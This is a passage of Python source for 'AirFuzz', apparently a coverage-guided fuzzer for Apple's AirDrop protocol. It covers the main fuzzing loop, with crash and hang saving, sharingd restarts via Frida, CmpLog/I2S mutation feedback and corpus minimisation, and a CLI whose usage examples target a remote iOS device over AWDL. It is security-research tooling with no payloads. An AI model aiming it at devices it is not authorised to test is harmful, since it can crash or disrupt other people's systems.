                        self.executor._reattach_frida(silent=False, crash_type="unknown")
                        last_restart_time = time.time()
                        last_restart_execs = stats["total_execs"]
                        self.engine.acknowledge_restart()

                        # Post-restart reseed: re-run a SAMPLE of corpus entries
                        # against fresh sharingd state to capture state-dependent edges.
                        # Cap at 50 entries to prevent multi-minute stalls.
                        if self.engine.stall_needs_reseed:
                            import random as _rng
                            reseed_new = 0
                            all_entries = list(self.corpus.entries)
                            reseed_entries = _rng.sample(all_entries, min(50, len(all_entries)))
                            for re_entry in reseed_entries:
                                try:
                                    resp, bmap = self.executor.execute(re_entry.input)
                                    self.corpus._total_execs += 1
                                    if bmap.edge_count() > 0:
                                        new_e, _ = self.corpus.evaluate(
                                            re_entry.input, bmap,
                                            exec_time_us=int(resp.elapsed_ms * 1000),
                                            response_status=resp.status,
                                            response_outcome=resp.outcome.value,
                                        )
                                        if new_e:
                                            reseed_new += 1
                                            self.scheduler.report_new_coverage(re_entry)
                                except Exception:
                                    pass
                            if reseed_new > 0:
                                print(f"  [*] Reseed found {reseed_new} new entries")
                            self.engine.acknowledge_reseed()
                    except Exception as e:
                        print(f"  [!] Restart failed: {e}")

                # 2. Generate mutated input
                mutated_input = self.engine.mutate(entry, self.corpus)

                # 2b. Crash signature avoidance — skip inputs that look like known crashes
                if self._should_skip_for_crash_avoidance(mutated_input):
                    # Count as execution but don't send — saves recovery time
                    self.corpus._total_execs += 1
                    continue

                # 3. Execute
                try:
                    if self.mode == "differential":
                        diff_result = self.executor.execute(mutated_input)
                        response = diff_result.macos_response
                        bitmap = diff_result.macos_bitmap

                        # Save differentials
                        if diff_result.is_interesting:
                            self.corpus.save_crash(
                                mutated_input, bitmap,
                                f"DIFFERENTIAL [{diff_result.severity}]: "
                                f"{diff_result.summary()}"
                            )
                    else:
                        response, bitmap = self.executor.execute(mutated_input)

                except Exception as e:
                    # Executor error — don't crash the fuzzer, but track failures
                    self._exec_errors = getattr(self, '_exec_errors', 0) + 1
                    if self._exec_errors == 1:
                        print(f"\n  [!] Executor error: {e}")
                    elif self._exec_errors % 5 == 0:
                        print(f"\n  [!] {self._exec_errors} consecutive executor errors: {e}")

                    # Aggressively recover: restart sharingd after 3 consecutive errors
                    if self._exec_errors == 3 and hasattr(self.executor, '_reattach_frida'):
                        print("  [*] 3 consecutive errors — force restarting sharingd...")
                        try:
                            self.executor._reattach_frida(silent=False, crash_type="unknown")
                            last_restart_time = time.time()
                            last_restart_execs = stats["total_execs"]
                        except Exception:
                            pass
                    elif self._exec_errors == 8 and hasattr(self.executor, 'check_alive'):
                        print("  [*] 8 consecutive errors — checking target...")
                        if not self.executor.check_alive():
                            print("  [!] Target unreachable — waiting for recovery...")
                            time.sleep(10)
                            if not self.executor.check_alive():
                                print("  [!] Target still dead after 10s.")

                    # Exponential backoff: 0.5 → 1 → 2 → ... → 5s max
                    backoff = min(0.5 * (2 ** min(self._exec_errors - 1, 3)), 5.0)
                    time.sleep(backoff)

                    # After 30 consecutive errors, assume target is dead
                    if self._exec_errors >= 30:
                        print(f"\n  [!] {self._exec_errors} consecutive errors. Target appears dead. Stopping.")
                        break
                    continue

                # Reset error counter on success
                self._exec_errors = 0

                # 4. Check for crashes/hangs
                if response.is_crash:
                    path = self.corpus.save_crash(
                        mutated_input, bitmap,
                        f"crash: {response.outcome.value} "
                        f"status={response.status} "
                        f"msg={response.error_msg}"
                    )
                    if path:
                        print(f"\n  *** CRASH: {response.error_msg} → {path}")
                        # Record crash signature for avoidance (pass PID for .ips lookup)
                        crashed_pid = getattr(self.executor, '_sharingd_pid', 0) or 0
                        self._record_crash_signature(mutated_input, crashed_pid)
                    else:
                        dup = self.corpus._dup_crash_count
                        print(f"\n  *** CRASH (dup #{dup}): {response.error_msg}")

                    # Crash recovery: check if target is still alive
                    if hasattr(self.executor, 'check_alive'):
                        print("  [*] Checking target liveness...")
                        if not self.executor.check_alive():
                            # V20: check_alive now calls _reactivate_full() internally.
                            # If it still fails, try one more full reactivation cycle.
                            crash_count = getattr(self.executor, '_crash_count', 0)
                            if crash_count >= 50:
                                print("  [!] 50+ crashes — stopping to prevent crash loop.")
                                break
                            print("  [!] First recovery failed. Trying second full reactivation...")
                            if hasattr(self.executor, '_reactivate_full'):
                                self.executor._reactivate_full()
                            if hasattr(self.executor, '_can_connect') and not self.executor._can_connect():
                                print("  [!] Target still dead after 2 full reactivations. Stopping.")
                                break
                        print("  [*] Target recovered. Continuing fuzzing...")

                elif response.is_hang:
                    self.corpus.save_hang(
                        mutated_input, bitmap,
                        f"hang: elapsed={response.elapsed_ms:.0f}ms"
                    )

                # 5. Evaluate coverage (local/differential only)
                #    Always count execution; evaluate() for corpus only when edges exist
                self.corpus._total_execs += 1

                # Feed CmpLog tokens to mutation engine dictionary
                if hasattr(self.executor, 'get_cmp_tokens'):
                    tokens = self.executor.get_cmp_tokens()
                    for t in tokens:
                        if t not in self.engine.dictionary:
                            self.engine.dictionary.append(t)
                            self.engine._dict_sync_needed = True

                # V9: Feed CmpLog pairs for I2S mutations
                if hasattr(self.executor, 'get_cmp_pairs'):
                    pairs = self.executor.get_cmp_pairs()
                    if pairs:
                        self.engine.feed_i2s_pairs(pairs)

                found_new = False
                if self.mode in ("local", "safe", "differential", "inprocess", "xpc") and bitmap.edge_count() > 0:
                    new_entry, diff = self.corpus.evaluate(
                        mutated_input, bitmap,
                        exec_time_us=int(response.elapsed_ms * 1000),
                        response_status=response.status,
                        response_outcome=response.outcome.value,
                    )
                    if new_entry:
                        self.scheduler.report_new_coverage(entry)
                        found_new = True

                # V9: MOpt — track which layer found new coverage
                last_layer = getattr(self.engine, '_last_layer', 'havoc')
                self.engine.record_layer_result(last_layer, found_new)

                # V10: I2S/Redqueen — run every 30 execs (was 50) for faster convergence
                if (self.engine._i2s_pairs and
                    stats["total_execs"] % 30 == 0 and
                    hasattr(self.executor, 'execute')):
                    try:
                        from .protocol.encoder import encode_input as _enc
                        wire = _enc(mutated_input)
                        i2s_candidates = self.engine.i2s_mutate(
                            mutated_input, wire
                        )
                        for i2s_inp in i2s_candidates:
                            try:
                                i2s_resp, i2s_bm = self.executor.execute(i2s_inp)
                                self.corpus._total_execs += 1
                                if i2s_bm.edge_count() > 0:
                                    i2s_entry, _ = self.corpus.evaluate(
                                        i2s_inp, i2s_bm,
                                        exec_time_us=int(i2s_resp.elapsed_ms * 1000),
                                        response_status=i2s_resp.status,
                                        response_outcome=i2s_resp.outcome.value,
                                    )
                                    if i2s_entry:
                                        self.scheduler.report_new_coverage(i2s_entry)
                            except Exception:
                                pass  # I2S is best-effort
                    except Exception:
                        pass

                # 6. Update display + adaptive mutation stall tracking
                self.engine.update_stall(self.corpus.virgin.total_edges_found())
                self.display.update(self.corpus, self.scheduler)

                # V15: Periodic corpus minimization — every 1000 execs, remove
                # duplicate-coverage entries to shrink the queue and speed up cycles.
                # Also saves corpus to disk to preserve progress.
                total_execs = self.corpus._total_execs
                if total_execs > 0 and total_execs % 1000 == 0:
                    before_size = self.corpus.size
                    self.corpus.minimize()
                    after_size = self.corpus.size
                    if before_size > after_size:
                        print(f"\n  [*] Corpus minimized: {before_size} → {after_size} entries")
                    # Periodic save to preserve progress
                    try:
                        self.corpus.save()
                    except Exception:
                        pass

        finally:
            # Save state and print report
            self.corpus.virgin.save(
                str(self.corpus.output_dir / "virgin_bits.bin")
            )
            self.display.final_report(self.corpus, self.scheduler)

            if hasattr(self.executor, 'teardown'):
                self.executor.teardown()

    def save_config(self):
        """Save fuzzer configuration to output directory."""
        config = {
            "mode": self.mode,
            "target_ip": self.target_ip,
            "port": self.port,
            "interface": self.interface,
            "timeout": self.timeout,
            "max_execs": self.max_execs,
            "max_time": self.max_time,
            "strategy": self.scheduler.strategy.value,
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
        }
        config_path = Path(self.output_dir) / "config.json"
        config_path.parent.mkdir(parents=True, exist_ok=True)
        with open(config_path, "w") as f:
            json.dump(config, f, indent=2)


# ─── CLI ──────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="AirFuzz — Coverage-guided AirDrop protocol fuzzer",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Fuzz local macOS sharingd with Frida coverage
  sudo python3 -m airfuzz --mode local

  # Fuzz iOS device over AWDL (black-box)
  python3 -m airfuzz --mode remote --target fe80::2075:20ff:fe1a:9ed8

  # Differential: macOS + iOS comparison
  sudo python3 -m airfuzz --mode differential --target fe80::2075:20ff:fe1a:9ed8

  # Run for 1 hour with FAST schedule
  sudo python3 -m airfuzz --mode local --max-time 3600 --strategy fast
        """,
    )

    parser.add_argument("--mode", choices=["local", "remote", "safe", "differential", "inprocess", "xpc", "kernel"],
                        default="safe",
                        help="Fuzzing mode (default: safe — no Frida injection, xpc — local Mach IPC, kernel — XNU kernel stack)")
    parser.add_argument("--target", "-t", type=str, default=None,
                        help="Target iOS IPv6 address (for remote/differential)")
    parser.add_argument("--port", "-p", type=int, default=8770,
                        help="Target port (default: 8770)")
    parser.add_argument("--interface", default="awdl0",
                        help="Network interface (default: awdl0)")
    parser.add_argument("--output", "-o", type=str, default="./airfuzz_output",
                        help="Output directory (default: ./airfuzz_output)")
    parser.add_argument("--strategy", choices=["fast", "coe", "explore",
                                                "exploit", "quad", "linear"],
                        default="fast",
                        help="Scheduling strategy (default: fast)")
    parser.add_argument("--timeout", type=float, default=2.5,
                        help="Per-execution timeout in seconds (default: 2.5)")
    parser.add_argument("--max-execs", type=int, default=0,
                        help="Maximum executions (0=unlimited)")
    parser.add_argument("--max-time", type=int, default=0,
                        help="Maximum runtime in seconds (0=unlimited)")
    parser.add_argument("--stalker-js", type=str, default=None,
                        help="Path to stalker.js (auto-detected)")
    parser.add_argument("--no-stalker", action="store_true", default=False,
                        help="Disable Stalker (use Interceptor-only coverage, safer on ARM64e)")
    parser.add_argument("--resume", type=str, default=None,
                        help="Resume from previous output directory")
    parser.add_argument("--seed-dir", type=str, nargs="+", default=None,
                        help="Import .pkl files from these dirs as extra seeds")

    args = parser.parse_args()

    fuzzer = AirFuzz(
        mode=args.mode,
        target_ip=args.target,
        port=args.port,
        interface=args.interface,
        output_dir=args.output,
        strategy=args.strategy,
        timeout=args.timeout,
        max_execs=args.max_execs,
        max_time=args.max_time,
        stalker_js=args.stalker_js,
        resume=args.resume,
        seed_dirs=args.seed_dir,
        use_stalker=not args.no_stalker,
    )

    fuzzer.save_config()
    fuzzer.setup()
    fuzzer.run()


if __name__ == "__main__":
    main()
